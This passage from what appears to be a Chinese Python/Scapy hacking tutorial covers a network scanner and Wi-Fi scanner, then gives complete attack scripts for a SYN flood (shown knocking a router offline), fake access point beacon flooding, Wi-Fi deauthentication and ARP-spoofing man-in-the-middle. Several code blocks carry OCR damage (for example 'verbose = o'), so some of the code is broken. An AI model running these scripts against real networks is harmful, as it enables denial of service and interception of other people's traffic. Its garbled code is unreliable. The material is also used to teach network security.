现在我们已经创建了这些数据包，我们需要使用`srp()`函数发送它们，该函数在[TCP/IP模型](https://en.wikipedia.org/wiki/Internet_protocol_suite)的第2层发送和接收数据包，我们将超时设置为3秒，以便## srp() 函数在第二层发送和接收数据包

```python
result = srp(packet, timeout=3, verbose=0)[0]
```

此时，`result` 变量是一个包含成对数据的列表，其格式为 `(发送的数据包, 接收的数据包)`。让我们遍历这个列表：

```python
# clients列表，我们将在接下来的循环中填充它
clients = []
for sent, received in result:
    # 对于每个响应，将IP和MAC地址追加到`clients`列表
    clients.append({'ip': received.psrc, 'mac': received.hwsrc})
```

我们对收到的数据包更感兴趣。更具体地说，我们将分别使用 `psrc` 和 `hwsrc` 属性来提取IP地址和MAC地址。

现在，我们需要做的就是打印刚刚填充好的这个列表：

```python
# 打印客户端列表
print("Available devices in the network:")
print("IP" + " " * 18 + "MAC")
for client in clients:
    print(" {:16} {} ".format(client['ip'], client['mac']))
```

#### 运行脚本

很好；让我们运行这个脚本：

```
$ python simple_network_scanner.py
```

以下是我的网络中的输出结果：

```
Available devices in the network:
```

| IP | MAC |
|---|---|
| 192.168.1.1 | 68:fo:ob:b7:83:bf |
| 192.168.1.109 | ea:de:ad:be:ef:ff |
| 192.168.1.105 | d8:15:6f:55:39:1a |
| 192.168.1.107 | c8:00:47:07:38:a6 |
| 192.168.1.166 | 48:10:7e:b2:9b:0a |

以上就是一个简单的网络扫描器！如果你觉得并非所有设备都被检测到了，那么请确保增加传递给 `srp()` 函数的超时时间，因为某些数据包可能需要一些时间才能到达。

### Wi-Fi 扫描器

在本节中，我们将使用 Scapy 构建一个 Wi-Fi 扫描器。如果你在这个领域已经有一段时间了，可能见过 `airodump-ng` 工具，它可以嗅探、捕获和解码 802.11 帧，并以漂亮的格式显示附近的无线网络。在本节中，我们将实现一个类似的功能。

本节假设你使用任何基于 Unix 的环境。同样，建议使用 Kali Linux 来完成这个。

#### 入门准备

为此，我们需要安装 Scapy（如果尚未安装）和 Pandas：

```
$ pip install pandas scapy
```

现在，如果你不在网络接口上启用监听模式，代码将无法运行；请安装 aircrack-ng（在 Kali Linux 中已预装）并运行以下命令：

```
$ airmon-ng start wlan0
```

`wlan0` 是我网络接口的名称。你可以使用 `iwconfig` 命令检查你的接口名称：

```
$ iwconfig
```

```
root@rock1kz:~/pythonscripts# iwconfig
lo        no wireless extensions.

wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.452 GHz  Tx-Power=20 dBm
             Retry short limit:7   RTS thr:off   Fragment thr:off
             Power Management:off

eth0      no wireless extensions.
```

你也可以使用 `iwconfig` 本身将你的网卡切换到监听模式：

- $ sudo ifconfig wlan0 down
- $ sudo iwconfig wlan0 mode monitor

如上图所示，我们的接口现在处于监听模式，并且名称变为 `wlan0mon`。

当然，你应该将 `wlan0` 替换为你自己的网络接口名称。

打开一个名为 `wifi_scanner.py` 的新 Python 文件，并导入必要的库：

```python
from scapy.all import *
from threading import Thread
import pandas
import time
import os
import sys
```

接下来，我们需要初始化一个空的数据帧来存储我们的网络信息：

```python
# 初始化一个空的网络数据框，它将包含所有附近的接入点
networks = pandas.DataFrame(columns=["BSSID", "SSID", "dBm_Signal", "Channel", "Crypto"])
```

```python
# 将BSSID（接入点的MAC地址）设置为索引
networks.set_index("BSSID", inplace=True)
```

因此，我将 BSSID（接入点的MAC地址）设置为每行的索引，因为它是每个设备的唯一标识。

#### 创建回调函数

Scapy 的 `sniff()` 函数接受一个回调函数，每当嗅探到一个数据包时就会执行该函数。让我们实现这个函数：

```python
def callback(packet):
    if packet.haslayer(Dot11Beacon):
        # 提取网络的MAC地址
        bssid = packet[Dot11].addr2
        # 获取网络名称
        ssid = packet[Dot11Elt].info.decode()
        try:
            dbm_signal = packet.dBm_AntSignal
        except:
            pass
        dbm_signal = "N/A"

        # 提取网络统计信息
        stats = packet[Dot11Beacon].network_stats()

        # 获取接入点的信道
        channel = stats.get("channel")

        # 获取加密类型
        crypto = stats.get("crypto")

        # 将网络信息添加到我们的数据框
        networks.loc[bssid] = (ssid, dbm_signal, channel, crypto)
```

这个回调函数确保嗅探到的数据包包含信标层。如果是这种情况，它将提取 BSSID、SSID（接入点名称）、信号强度和一些统计信息。Scapy 的 `Dot11Beacon` 类拥有出色的 `network_stats()` 函数，可以从网络中提取有价值的信息，例如信道、速率和加密类型。最后，我们将这些信息以 BSSID 为索引添加到数据框中。

你会遇到一些没有 SSID（`ssid` 等于 `""`）的网络，这表明它是一个隐藏网络。在隐藏网络中，接入点会将信息字段留空以隐藏网络名称。使用此脚本你仍然可以发现它们，只是没有网络名称。现在我们需要一种方法来可视化这个数据框。由于我们将使用 `sniff()` 函数（该函数在主线程中阻塞并开始嗅探），我们需要使用一个单独的线程来打印 `networks` 数据框的内容，以下代码实现了这一点：

```python
def print_all():
    # 打印所有网络，并每0.5秒清除一次控制台
    while True:
        os.system("clear")
        print(networks)
        time.sleep(0.5)
```

你会注意到，如果运行此代码，并非所有附近的网络都可用。那是因为我们只监听一个 WLAN 信道。我们可以使用 `iwconfig` 命令来更改信道。以下是对应的 Python 函数：

```python
def change_channel():
    ch = 1
    while True:
        # 更改接口的信道
        os.system(f"iwconfig {interface} channel {ch}")
        # 每0.5秒将信道从1切换到14
        ch = ch % 14 + 1
        time.sleep(0.5)
```

例如，如果你想切换到信道 2，命令将是：

```
$ iwconfig wlan0mon channel 2
```

请注意，信道 12 和 13 仅允许在低功率模式下使用，因为它们可能干扰美国的卫星无线电波，而信道 14 被禁止，仅在日本允许。这个函数会每 0.5 秒将信道从 1 到 14 递增切换。现在让我们编写主代码：

```python
if __name__ == "__main__":
    # 接口名称，使用iwconfig检查
    interface = sys.argv[1]

    # 启动打印所有网络的线程
    printer = Thread(target=print_all)
    printer.daemon = True
    printer.start()

    # 启动更改信道的线程
    channel_changer = Thread(target=change_channel)
    channel_changer.daemon = True
    channel_changer.start()

    # 开始嗅探
    sniff(prn=callback, iface=interface)
```

以下是我们正在做的事情：
首先，我们从命令行参数中读取接口名称。
我们启动一个线程，该线程将打印和清除屏幕。注意，我们将该线程的 `daemon` 属性设置为 `True`，这样当程序退出时该线程也会结束。
我们启动负责更改 Wi-Fi 信道的线程。
最后，我们运行 `sniff()` 并将回调函数和接口传递给它。

### 运行代码

现在让我们运行代码：

```
$ python wifi_scanner.py wlan0mon
```

我将 `wlan0mon` 传递给了脚本，因为那是切换到监听模式时的接口名称。以下是运行几秒后的屏幕截图：

扫描完成后，你可以使用以下命令将网络接口恢复到管理模式：

```
$ airmon-ng stop wlan0mon
```

好了！我们完成了；我们使用 Scapy 库编写了一个简单的 Wi-Fi 扫描器，它可以嗅探和解码接入点传输的信标帧。它们用于宣告接入点的存在。

### **无线网络。**

### 发起 SYN 泛洪攻击

#### 简介

SYN 泛洪攻击是一种常见的拒绝服务攻击形式，攻击者向目标系统（可以是路由器、防火墙、入侵防御系统（IPS）等）发送一系列 SYN 请求，以消耗其资源，从而阻止合法客户端建立正常连接。

TCP SYN 泛洪攻击利用了 TCP 三次握手的第一部分，由于每个 TCP 协议连接都需要它，因此这种攻击被证明是危险的，并且可以导致多个网络组件瘫痪。

要理解 SYN 泛洪攻击，我们首先需要讨论一下 [TCP 三次握手](https://example.com)：

![](img/34289ac1ca48c20ab28889d99565e5a4_368_0.png)

#### TCP 三次握手

当客户端希望通过 TCP 协议与服务器建立连接时，客户端和服务器会交换一系列消息：
客户端通过向服务器发送 SYN 来请求连接。
服务器以 SYN-ACK（确认请求）进行响应。

客户端以 ACK 响应，连接开始。
SYN 泛洪攻击涉及一个恶意用户，该用户重复发送 SYN 数据包，但不以 ACK 响应，并且通常使用不同的源端口，这使得服务器无法察觉攻击，并对每个端口的每次尝试都以 SYN-ACK 数据包进行响应（上图中的红色和绿色部分）。这样，服务器将很快无法响应合法客户端。
在本节中，我们将使用 Python 中的 Scapy 库来实现 SYN 泛洪攻击。如果您尚未安装 Scapy：
$ pip install scapy

打开一个名为 `syn_flood.py` 的新 Python 文件，并导入以下内容：

```
from scapy.all import *
import argparse
```

让我们使用 `argparse` 模块创建一个基本的命令行解析器：

```
# create an ArgumentParser object
parser = argparse.ArgumentParser(description="Simple SYN Flood Script")
parser.add_argument("target_ip", help="Target IP address (e.g router's IP)")
parser.add_argument("-p", "--port", type=int, help="Destination port (the port of the target's machine service, e.g 80 for HTTP, 22 for SSH and so on).")
# parse arguments from the command line
args = parser.parse_args()
# target IP address (should be a testing router/firewall)
target_ip = args.target_ip

# the target port u want to flood
target_port = args.port
```

我们将通过终端/命令提示符指定目标 IP 地址和端口。

#### 伪造数据包

现在让我们伪造 SYN 数据包，从 IP() 层开始：

```
# forge IP packet with target ip as the destination IP address
ip  = IP( dst = target_ip )
# or if you want to perform IP Spoofing (will work as well)
# ip = IP(src=RandIP("192.168.1.1/24"), dst=target_ip)
```

我们将 dst 属性指定为目标 IP 地址；我们也可以将 src 地址设置为私有网络范围内的随机伪造 IP 地址（如上面注释代码所示），这同样有效。

接下来，让我们构建 TCP 层：

```
# forge a TCP SYN packet with a random source port
# and the target port as the destination port
tcp  = TCP( sport  = RandShort (), dport = target_port , flags = "S" )
```

因此，我们将源端口（sport）设置为随机短整型（范围从 1 到 65535，就像端口一样），并将 dport（目标端口）设置为我们的目标端口。在本例中，它是 HTTP 服务。

我们还将标志设置为 "S"，表示 SYN 类型。

现在让我们添加一些泛洪原始数据来占用网络：

```
# add some flooding data (1KB in this case, don’t increase it too much,
# otherwise, it won’t work.)
raw = Raw ( b "X" * 1024 )
```

太好了，现在让我们堆叠各层并发送数据包：

```
# stack up the layers
p = ip / tcp / raw
# send the constructed packet in a loop until CTRL+C is detected
send ( p , loop = 1 , verbose = 0 )
```

因此，我们使用了 send() 函数，该函数在第 3 层发送数据包；我们将 loop 参数设置为 1 以持续发送，直到按下 CTRL+C，并将 verbose 设置为 0，这样在过程中不会打印任何内容（静默模式）。

### 运行代码

脚本完成了！现在，我将针对我的家庭路由器（IP 地址为 192.168.1.1）的 80 端口运行此脚本：

```
$ python syn_flood.py 192.168.1.1 -p 80
```

如果您想尝试针对您的路由器，请确保您拥有正确的 IP 地址，您可以通过 Windows 和 macOS/Linux 中的 ipconfig 和 ip route 命令分别获取默认网关地址。

几秒钟后，果然，路由器停止工作，我失去了连接：

```
Reply from 192.168.1.1: bytes=32 time=1ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=3ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=3ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Request timed out.
Request timed out.
Request timed out.
Request timed out.
```

这是 Windows 上 ping -t 192.168.1.1 命令的输出；您也可以尝试一下。
这是从攻击者以外的另一台机器捕获的，因此路由器不再响应。
要恢复正常，您可以停止攻击（按 CTRL+C），或者如果设备仍然没有响应，请继续重启它。好了！我们完成了这段代码！

如果您尝试在本地计算机上运行该脚本，您会注意到计算机变得繁忙，并且延迟会显著增加。您也可以在多个终端甚至其他机器上运行该脚本。看看您是否能关闭本地计算机的网络！

### 创建伪造接入点

您是否曾想过您的笔记本电脑或手机如何知道附近有哪些可用的无线网络？这很简单。无线接入点持续向所有附近的无线设备发送信标帧；这些帧包含有关接入点的信息，例如 SSID（名称）、加密类型、MAC 地址等。

在本节中，您将学习如何使用 Python 中的 Scapy 库向空中发送信标帧，以伪造无线接入点！

我们需要安装 Scapy 和 Faker 库：

```
$ pip install faker scapy
```

我们需要 Faker 库来随机生成接入点名称和 MAC 地址。

强烈建议您在 Kali Linux 环境中操作，因为它提供了我们需要的预装工具。

#### 启用监听模式

在深入研究令人兴奋的代码之前，您需要在网络接口卡上启用监听模式：

您需要确保您使用的是基于 Unix 的系统。

安装

```
$ apt-get install aircrack-ng
```

aircrack-ng 工具在 Kali Linux 中是预装的，因此如果您使用的是 Kali，则不应运行此命令。

现在让我们使用 airmon-ng 命令启用监听模式：

```
root@rockikz:~# airmon-ng start wlan 0
```

| PHY | 接口 | 驱动程序 | 芯片组 |
|-----|-----------|--------|---------|
| phy 0 | wlan 0 | ath9k_htc | Atheros Communications, Inc. TP-Link TL-WN821N v3 / TL-WN822N v2 802.11n [Atheros AR7010+AR9287] |

(mac80211 monitor mode vif enabled for [phy 0]wlan 0 on [phy 0]wlan 0 mon)

(mac80211 station mode vif disabled for [phy 0]wlan 0)

在我的例子中，我的 USB WLAN 棒名为 wlan0；您应该运行 ifconfig 命令来查看您正确的网络接口名称。

#### 简单示例

好了，现在一切都准备就绪。让我们先从一个简单的示例开始：

```
from scapy.all import *
# interface to use to send beacon frames, must be in monitor mode
iface = "wlan0mon"
# generate a random MAC address (built-in in scapy)
sender_mac = RandMAC()
# SSID (name of access point)
ssid = "Test"
# 802.11 frame
dot11 = Dot11(type = 0, subtype = 8, addr1 = "ff:ff:ff:ff:ff:ff",
              addr2 = sender_mac, addr3 = sender_mac)
# beacon layer
beacon = Dot11Beacon()
# putting ssid in the frame
essid = Dot11Elt(ID = "SSID", info = ssid, len = len(ssid))
# stack all the layers and add a RadioTap
frame = RadioTap()/dot11/beacon/essid
# send the frame in layer 2 every 100 milliseconds forever
# using the `iface` interface
sendp(frame, inter = 0.1, iface = iface, loop = 1)
```

我们使用 `RandMAC()` 函数生成一个随机 MAC 地址，设置我们要创建的接入点的名称，然后制作一个 802.11 帧。`Dot11()` 的字段如下：
- `type=0` 表示这是一个管理帧。
- `subtype=8` 表明此管理帧是一个信标帧。
- `addr1` 指的是目标 MAC 地址，换句话说，是接收方的 MAC 地址。这里我们使用广播地址。如果你希望这个伪造的接入点只出现在目标设备上，可以使用目标的 MAC 地址。
- `addr2` 是源 MAC 地址，即发送方的 MAC 地址。
- `addr3` 是接入点的 MAC 地址。

因此，`addr2` 和 `addr3` 应该使用相同的 MAC 地址，因为发送方就是接入点！
我们创建包含 SSID 信息的信标帧，然后将它们组合在一起，并使用 Scapy 的 `sendp()` 函数发送。
在我们将接口设置为监听模式并执行脚本后，应该会在可用的 Wi-Fi 接入点列表中看到类似这样的内容：

![](img/34289ac1ca48c20ab28889d99565e5a4_377_0.png)

### 伪造多个伪造接入点

现在，让我们更进一步，同时创建多个伪造接入点：

```python
from scapy.all import *
from threading import Thread
from faker import Faker

def send_beacon(ssid, mac, infinite=True):
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                  addr2=mac, addr3=mac)
    # type=0: 管理帧
    # subtype=8: 信标帧
    # addr1: 接收方 MAC 地址
    # addr2: 发送方 MAC 地址
    # addr3: 接入点（AP）的 MAC 地址

    # 信标帧
    beacon = Dot11Beacon()

    # 我们注入 SSID 名称
    essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))

    # 堆叠所有层并添加 RadioTap
    frame = RadioTap()/dot11/beacon/essid

    # 发送帧
    if infinite:
        sendp(frame, inter=0.1, loop=1, iface=iface, verbose=0)
    else:
        sendp(frame, iface=iface, verbose=0)

if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="伪造接入点生成器")
    parser.add_argument("interface", default="wlan0mon", help="用于发送信标帧的接口，必须处于监听模式")
    parser.add_argument("-n", "--access-points", type=int, dest="n_ap", help="要生成的接入点数量")
    args = parser.parse_args()

    n_ap = args.n_ap
    iface = args.interface

    # 生成随机的 SSID 和 MAC 地址
    faker = Faker()
    # 生成一个包含随机 SSID 及其对应随机 MAC 地址的列表
    ssids_macs = [(faker.name(), faker.mac_address()) for i in range(n_ap)]

    for ssid, mac in ssids_macs:
        # 为每个接入点启动一个单独的线程来发送信标帧
        Thread(target=send_beacon, args=(ssid, mac)).start()
```

我将前面的代码封装在一个函数中，使用 faker 模块生成了随机的 MAC 地址和 SSID，然后为每个接入点启动了一个独立的线程。

### 运行代码

一旦你执行该脚本，接口将每 100 毫秒发送五个信标帧（至少在理论上如此）。这将导致出现 n 个伪造的接入点。
让我们运行代码并生成五个伪造的接入点：
`$ python fake_access_points_forger.py wlan0mon -n 5`
看看这个：

![](img/34289ac1ca48c20ab28889d99565e5a4_382_0.png)

这是我在 Android 系统上使用 `-n 7` 运行时的效果：

![](img/34289ac1ca48c20ab28889d99565e5a4_384_0.png)

Wi-Fi

WI-FI 直连

高级选项

开启

![](img/34289ac1ca48c20ab28889d99565e5a4_384_1.png)

BNHOMA
已连接

![](img/34289ac1ca48c20ab28889d99565e5a4_384_2.png)

Colleen Bautista

![](img/34289ac1ca48c20ab28889d99565e5a4_384_3.png)

David Washington DDS

![](img/34289ac1ca48c20ab28889d99565e5a4_384_4.png)

Elizabeth Berg

![](img/34289ac1ca48c20ab28889d99565e5a4_384_5.png)

Joseph Rosales

![](img/34289ac1ca48c20ab28889d99565e5a4_384_6.png)

Matthew Jackson

![](img/34289ac1ca48c20ab28889d99565e5a4_384_7.png)

Ryan Burgess

![](img/34289ac1ca48c20ab28889d99565e5a4_384_8.png)

Thomas Nguyen

![](img/34289ac1ca48c20ab28889d99565e5a4_384_9.png)

添加网络

这很神奇。请注意，连接到这些接入点中的任何一个都会失败，因为它们不是真正的接入点，只是一个假象！

### 强制设备断开网络连接

#### 简介

在本节中，我们将了解如何使用 Scapy 将设备从特定网络中踢出，即使你并未连接到该网络。这可以通过使用处于监听模式的网络设备在空中发送解除认证帧来实现。攻击者可以在任何时候向无线接入点发送带有伪造的受害者 MAC 地址的解除认证帧，导致接入点与该用户解除认证。你可能猜到了，该协议不要求对此帧进行任何加密；攻击者只需要知道受害者的 MAC 地址，而使用类似 airodump-ng 的工具很容易捕获到这个地址。幸运的是，对于解除认证帧，Scapy 有一个数据包类 `Dot11Deauth()`，它完全符合我们的需求。它接受一个 802.11 原因代码作为参数，我们将选择值 7，正如[此处](https://www.oreilly.com/library/view/80211-wireless-networks/0596100523/ch04s04.html)所述，这是一个从未关联的工作站接收到的帧。

#### 启用监听模式

与之前的章节一样，建议你运行 Kali Linux，尽管任何基于 Unix 的系统也可以工作。你可以使用以下方法之一启用监听模式：

```
$ sudo ifconfig wlan0 down
$ sudo iwconfig wlan0 mode monitor
```

或者，更推荐使用 airmon-ng（需要在你的基于 Unix 的机器上安装 aircrack-ng）：

```
$ sudo airmon-ng start wlan0
```

同样，我的网络接口名为 `wlan0`，但你应该使用你自己的正确网络接口名称；你可以通过 `ifconfig` 或其他命令获取它。

#### 编写代码

打开一个新的 Python 文件并导入 Scapy：

```python
from scapy.all import *
```

现在，让我们编写一个负责解除认证的函数：

```python
def deauth(target_mac, gateway_mac, inter=0.1, count=None, loop=1, iface="wlan0mon", verbose=1):
    # 802.11 帧
    # addr1: 目标 MAC 地址
    # addr2: 源 MAC 地址
    # addr3: 接入点 MAC 地址
    dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)

    # 将它们堆叠起来
    packet = RadioTap()/dot11/Dot11Deauth(reason=7)

    # 发送数据包
    sendp(packet, inter=inter, count=count, loop=loop, iface=iface, verbose=verbose)
```

这一次，我们将 `Dot11Deauth()` 堆叠在 `RadioTap()` 和我们的 802.11 (`Dot11`) 帧之上。
当发送此数据包时，接入点请求与目标解除认证；这就是为什么我们将目标 MAC 地址设置为目标设备的 MAC 地址，将源 MAC 地址设置为接入点的 MAC 地址。
最后，我们重复发送堆叠的帧。
你也可以将广播地址 `ff:ff:ff:ff:ff:ff` 设置为 `addr1`（`target_mac`），这将导致完全拒绝服务，因为没有设备能够连接到该接入点；这是非常有害的！

让我们像往常一样通过 argparse 来包装代码：

```python
if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="一个用于发送解除认证帧的 Python 脚本")
    parser.add_argument("target", help="要解除认证的目标 MAC 地址。")
    parser.add_argument("gateway", help="目标已认证的网关 MAC 地址")
    parser.add_argument("-c", "--count", help="要发送的解除认证帧数量，指定 0 表示无限发送，默认为 0", default=0)
    parser.add_argument("--interval", help="两帧发送之间的频率，默认为 100ms", default=0.1)
    parser.add_argument("-i", dest="iface", help="使用的接口，必须处于监听模式，默认为 'wlan0mon'", default="wlan0mon")
    parser.add_argument("-v", "--verbose", help="是否打印消息", action="store_true")

    # 解析参数
    args = parser.parse_args()

    target = args.target
```

```markdown
### 运行代码

gateway = args.gateway
count = int(args.count)
interval = float(args.interval)
iface = args.iface
verbose = args.verbose

if count == 0:
    # 如果 count 为 0，意味着我们将循环运行（直到被中断）
    loop = 1
    count = None
else:
    loop = 0

# 打印一些信息
if verbose:
    if count:
        print(f"[+] 每 {interval} 秒发送 {count} 个帧...")
    else:
        print(f"[+] 每 {interval} 秒持续发送帧...")

# 发送解除认证帧
deauth(target, gateway, interval, count, loop, iface, verbose)
```

我们为解析器添加了各种参数：

| 参数     | 描述                                                                 |
|----------|----------------------------------------------------------------------|
| target   | 要解除认证的目标 MAC 地址。                                          |
| gateway  | 目标所认证的网关 MAC 地址，通常是接入点。                            |
| count    | 要发送的解除认证帧数量，指定为 0 将无限发送，直到脚本被中断。        |
| interval | 两帧之间的发送频率，单位为秒。                                       |
| iface    | 要使用的接口名称，必须处于监控模式才能工作。                         |
| verbose  | 是否在攻击过程中打印消息。                                           |

现在你可能在想，如果我们没有连接到那个网络，我们如何获取网关和目标的 MAC 地址呢？这是一个很好的问题。当你的网卡设置为监控模式时，你可以使用 Linux（在安装 aircrack-ng 后）中的以下命令嗅探空中的数据包：

```bash
$ airodump-ng wlan0mon
```

这个命令将持续嗅探 802.11 信标帧，并为你整理出 Wi-Fi 网络和附近已连接的设备。

你也可以使用 Wireshark、tcpdump 或任何数据包捕获工具，包括 Scapy 本身！只需确保已启用监控模式。

以下是我机器上运行 airodump-ng 时的输出：

![](img/34289ac1ca48c20ab28889d99565e5a4_395_0.png)

上面的行是可用接入点的列表。下方是连接到接入点的设备列表。例如，我可以使用以下命令解除我的设备 (EA:DE:AD:BE:EF:FF) 的关联：

```
$ python scapy_deauth.py ea:de:ad:be:ef:ff 68:ff:7b:b7:83:be -i wlan0mon -v -c 100 --interval 0.1
```

因为它与 MAC 地址为 68:FF:7B:B7:83:BE 的接入点相关联，所以我必须将其添加到命令行参数中。以下是输出：

![](img/34289ac1ca48c20ab28889d99565e5a4_395_1.png)

使用上述命令，目标机器将与接入点断开连接 10 秒。你可以传递 `-c 0` 来持续发送解除认证帧，直到你通过 CTRL+C 退出程序。

以下是目标机器在攻击前的屏幕截图：

![](img/34289ac1ca48c20ab28889d99565e5a4_396_0.png)

以下是解除认证期间的截图：

![](img/34289ac1ca48c20ab28889d99565e5a4_396_1.png)

如你所见，我们成功实施了解除认证攻击！请注意，如果目标和接入点距离攻击者的机器太远，攻击将无法奏效；它们必须都在可达范围内，这样目标机器才能正确接收数据包。你可能想知道这有什么用？嗯，让我们看看：解除认证攻击的主要目的之一是迫使客户端连接到一个“邪恶”接入点，该接入点可以捕获客户端与恶意接入点之间传输的网络数据包。它也有助于捕获 WPA 四次握手，然后攻击者需要破解 WPA 密码。有趣的是，你还可以跟你的朋友开个玩笑！

### ARP 欺骗攻击

#### 什么是 ARP 欺骗

简而言之，这是一种制造中间人处境的方法。从技术上讲，这是一种攻击者向网络（或特定主机）发送伪造 ARP 数据包（虚假数据包）的技术，使攻击者能够实时拦截、更改或修改网络流量。

一旦你（作为攻击者）成为中间人，你实际上可以拦截或修改进出受害者设备的所有内容。因此，在本节中，我们将编写一个 Python 脚本来实现这一点。

在常规网络中，所有设备通常与网关通信，然后连接到互联网，如下图所示：

![](img/34289ac1ca48c20ab28889d99565e5a4_399_0.png)

现在，如果攻击者想要执行 ARP 欺骗攻击，他们将向两个主机发送 ARP 响应数据包：

-   向网关发送 ARP 响应，声称“我有受害者的 IP 地址”
-   向受害者发送 ARP 响应，声称“我有网关的 IP 地址”

下图演示了这一点：

![](img/34289ac1ca48c20ab28889d99565e5a4_400_0.png)

这将允许攻击者处于中间人处境，如下所示：

![](bbox=[0, 0, 1, 0.4])

此时，一旦受害者发送任何数据包（例如 HTTP 请求），它将首先传递到攻击者的机器。然后，攻击者会将数据包转发给网关。

所以正如你可能注意到的，普通用户（受害者）并不知道这次攻击。换句话说，他们无法发现他们正在被攻击。

好了，理论够多了！让我们开始实践。

#### Python 脚本入门

虽然这将在基于 Unix 和 Windows 的机器上完美运行，但如果你使用 Windows，则必须安装 pywin32：

```
$ pip install pywin32
```

打开一个新的 Python 文件，命名为 `arp_spoof.py`，并导入以下库：

```python
from scapy.all import Ether, ARP, srp, send
import argparse
import time
import os
```

为了让攻击者能够将受害者的数据包转发到网关，反之亦然，必须启用 IP 转发。因此，我创建了两个独立的函数来启用 IP 转发；一个用于基于 Unix 的系统，一个用于 Windows。

#### 启用 IP 转发

对于类 Unix 用户，你需要将 `/proc/sys/net/ipv4/ip_forward` 文件的值从 0 更改为 1，表示已启用，这需要 root 权限。

以下函数实现了这一点：

```python
def _enable_linux_iproute():
    """在基于 Linux 的发行版中启用 IP 路由（IP 转发）"""
    file_path = "/proc/sys/net/ipv4/ip_forward"
    with open(file_path) as f:
        if f.read() == 1:
            # 已启用
            return
    with open(file_path, "w") as f:
        print(1, file=f)
```

对于 Windows 用户，我在项目目录下的 `arp-spoof` 文件夹中准备了 `services.py`，它将帮助我们轻松地与 Windows 服务进行交互。以下函数导入该文件并启动 RemoteAccess 服务：

```python
def _enable_windows_iproute():
    """在 Windows 中启用 IP 路由（IP 转发）"""
    from services import WService
    # 启用远程访问服务
    service = WService("RemoteAccess", verbose=True)
    service.start()
```

现在，让我们制作一个在所有平台上启用 IP 转发的函数：

```python
def enable_ip_route(verbose=True):
    """启用 IP 转发"""
    if verbose:
        print("[!] 正在启用 IP 路由...")
    _enable_windows_iproute() if "nt" in os.name else _enable_linux_iproute()
    if verbose:
        print("[!] IP 路由已启用。")
```

#### 实现 ARP 欺骗攻击

现在让我们进入有趣的部分。首先，我们需要一个实用函数，它允许我们获取网络中任何机器的 MAC 地址：

```python
def get_mac(ip):
    """返回连接到网络的任何设备的 MAC 地址
        如果 ip 未响应，则返回 None"""
    ans, _ = srp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip),
                 timeout=3, verbose=0)
    if ans:
        return ans[0][1].src
```

我们使用 Scapy 的 `srp()` 函数将请求作为数据包发送，并持续监听响应；在这种情况下，我们发送 ARP 请求并监听任何 ARP 回复。

由于我们将 `pdst` 属性设置为目标 IP，我们应该收到来自该 IP 的 ARP 响应，响应数据包中包含其 MAC 地址。

接下来，我们将创建一个执行我们核心工作的函数；给定一个目标 IP 地址和一个主机 IP 地址，它会更改目标 IP 地址的 ARP 缓存，声称我们拥有该主机的 IP 地址：

```python
def spoof(target_ip, host_ip, verbose=True):
    """欺骗 `target_ip`，声称我们是 `host_ip`。
    这是通过更改目标的 ARP 缓存（投毒）来实现的"""
    # 获取目标的 mac 地址
    target_mac = get_mac(target_ip)
    # 构造 ARP 'is-at' 操作数据包，换句话说；一个 ARP 响应
    # 我们没有指定 'hwsrc'（源 MAC 地址）
    # 因为默认情况下，'hwsrc' 是发送者的真实 MAC 地址（我们自己的）
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, op='is-at')
```

#### 发送数据包

# verbose = o 表示我们发送数据包时不会打印任何信息

send ( arp_response , verbose = o )

if verbose :

# 获取我们正在使用的默认接口的 MAC 地址

self_mac = ARP().hwsrc

print ( "[+] 已发送至 {} : {} 的 MAC 地址是 {} " . format ( target_ip , host_ip , self_mac ))

上述代码使用我们刚刚创建的 `get_mac()` 函数获取目标的 MAC 地址，构造恶意 ARP 回复，然后将其发送出去。
一旦我们想停止攻击，就需要将真实的地址重新分配给目标设备（以及网关），如果不这样做，受害者将失去互联网连接，并且明显有事情发生了，我们不想那样做，因此我们将按顺序发送七个合法的 ARP 回复数据包（一种常见做法）：

```python
def restore ( target_ip , host_ip , verbose = True ):
    """恢复常规网络的正常过程
    这通过向 `target_ip` 发送原始信息
    （`host_ip` 的真实 IP 和 MAC 地址）来实现"""

    # 获取目标的真实 MAC 地址
    target_mac = get_mac ( target_ip )

    # 获取被欺骗主机（网关，即路由器）的真实 MAC 地址
    host_mac = get_mac ( host_ip )

    # 构造恢复数据包
    arp_response = ARP( pdst = target_ip , hwdst = target_mac ,
    psrc = host_ip , hwsrc = host_mac , op = "is-at" )

    # 发送恢复数据包
    # 为了确保将网络恢复到正常状态
    # 我们将每个回复发送七次 (count=7)
    send ( arp_response , verbose = o , count = 7 )

    if verbose :

        print("[+] 已发送至 {} : {} 的 MAC 地址是 {} ".format(target_ip, host_ip, host_mac))
```

这类似于 `spoof()` 函数；唯一的区别是它发送的是几个合法的数据包。换句话说，它发送的是准确信息。

现在我们需要编写主代码，它同时且无限期地欺骗目标和主机（网关），直到按下 CTRL+C 为止，这样我们才能恢复原始地址：

```python
def arpspoof(target, host, verbose=True):
    """执行 ARP 欺骗攻击"""

    # 启用 IP 转发
    enable_ip_route()

    try :
        while True :
            # 告诉 'target' 我们是 'host'
            spoof ( target , host , verbose )

            # 告诉 'host' 我们是 'target'
            spoof ( host , target , verbose )

            # 休眠一秒
            time . sleep ( 1 )

    except KeyboardInterrupt :
        print ( "[!] 检测到 CTRL+C ！正在恢复网络，请等待..." )

        # 恢复网络
        restore ( target , host )
        restore ( host , target )
```

